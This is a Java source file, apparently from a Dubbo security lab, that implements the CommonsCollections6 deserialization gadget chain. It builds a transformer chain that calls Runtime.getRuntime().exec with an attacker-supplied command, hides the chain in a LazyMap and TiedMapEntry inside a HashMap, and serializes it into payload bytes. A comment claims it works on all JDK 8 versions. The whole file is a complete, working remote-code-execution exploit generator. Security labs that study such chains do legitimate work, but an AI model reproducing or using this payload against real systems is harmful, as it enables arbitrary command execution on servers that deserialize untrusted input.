package org.dubbo.sec.lab.common.payload;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.keyvalue.TiedMapEntry;
import org.apache.commons.collections.map.LazyMap;

import java.io.ByteArrayOutputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.util.HashMap;
import java.util.Map;

/**
 * CC6: HashMap.readObject() -> TiedMapEntry.hashCode() -> LazyMap.get() -> ChainedTransformer
 * Most reliable CC chain — works on all JDK 8 versions including 8u65+.
 */
public class CommonsCollections6 implements GadgetChain {

    @Override
    public byte[] getPayload(String command) throws Exception {
        Transformer[] transformers = new Transformer[]{
            new ConstantTransformer(Runtime.class),
            new InvokerTransformer("getMethod",
                new Class[]{String.class, Class[].class},
                new Object[]{"getRuntime", new Class[0]}),
            new InvokerTransformer("invoke",
                new Class[]{Object.class, Object[].class},
                new Object[]{null, new Object[0]}),
            new InvokerTransformer("exec",
                new Class[]{String.class},
                new Object[]{command})
        };
        Transformer chain = new ChainedTransformer(transformers);

        Map innerMap = new HashMap();
        Map lazyMap = LazyMap.decorate(innerMap, new ConstantTransformer("placeholder"));

        TiedMapEntry entry = new TiedMapEntry(lazyMap, "dummy");

        HashMap<Object, Object> map = new HashMap<>();
        map.put(entry, "value");

        lazyMap.remove("dummy");

        Field factoryField = LazyMap.class.getDeclaredField("factory");
        factoryField.setAccessible(true);
        factoryField.set(lazyMap, chain);

        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(baos);
        oos.writeObject(map);
        oos.close();
        return baos.toByteArray();
    }

    @Override
    public String getName() { return "CommonsCollections6"; }

    @Override
    public boolean isAvailable() {
        try {
            Class.forName("org.apache.commons.collections.functors.InvokerTransformer");
            Class.forName("org.apache.commons.collections.keyvalue.TiedMapEntry");
            return true;
        } catch (ClassNotFoundException e) {
            return false;
        }
    }
}
